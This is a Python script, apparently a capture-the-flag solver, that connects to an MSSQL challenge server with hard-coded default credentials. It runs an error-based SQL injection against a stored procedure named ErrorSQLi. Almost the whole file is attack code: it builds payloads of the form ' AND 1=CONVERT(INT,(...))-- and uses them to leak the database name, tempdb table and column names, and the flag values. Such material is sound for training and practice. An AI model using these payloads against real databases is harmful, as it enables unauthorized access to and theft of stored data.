#!/usr/bin/env python3
import os
import re
import sys

import pymssql


HOST = os.environ.get("MSSQL_HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("MSSQL_PORT", "10361"))
USER = os.environ.get("MSSQL_USER", "worker")
PASSWORD = os.environ.get("MSSQL_PASSWORD", "NorthSec2023!")


def connect(as_dict=False):
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        as_dict=as_dict,
    )


def direct_queries():
    checks = [
        ("flags_id3", "SELECT flag FROM flags WHERE id=3"),
        ("error_table", "SELECT * FROM ErrorSQLiTable"),
        (
            "hidden_base_tables",
            "SELECT name FROM sys.objects WHERE name LIKE '%Error%' OR name LIKE '%flag%' OR name LIKE '%SQLi%'",
        ),
    ]
    with connect(as_dict=True) as conn:
        cur = conn.cursor()
        for label, sql in checks:
            print(f"\n-- direct {label} --")
            try:
                cur.execute(sql)
                for row in cur.fetchall():
                    print(repr(row))
            except Exception as exc:
                print("ERROR:", repr(exc))


def exec_payload(cur, payload):
    try:
        cur.execute("EXEC god.dbo.ErrorSQLi @username=%s, @password=%s", (payload, "x"))
        rows = cur.fetchall()
        return ("rows", repr(rows))
    except Exception as exc:
        return ("error", repr(exc))


def conversion_payload(expr):
    return f"' AND 1=CONVERT(INT,({expr}))--"


def main():
    direct_queries()
    exprs = [
        "SELECT DB_NAME()",
        "SELECT TOP 1 name FROM tempdb.sys.tables ORDER BY create_date DESC",
        "SELECT TOP 1 name FROM tempdb.sys.tables WHERE name LIKE '#%' ORDER BY create_date DESC",
        "SELECT TOP 1 name FROM tempdb.sys.columns ORDER BY object_id DESC",
        "SELECT TOP 1 flag FROM flags WHERE id=3",
        "SELECT TOP 1 flag_table_name FROM ErrorSQLiTable",
        "SELECT TOP 1 flag_column_name FROM ErrorSQLiTable",
    ]
    with connect(as_dict=False) as conn:
        cur = conn.cursor()
        for expr in exprs:
            payload = conversion_payload(expr)
            print(f"\n-- payload len={len(payload)} expr={expr!r} --")
            print(payload)
            kind, text = exec_payload(cur, payload)
            print(kind, text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
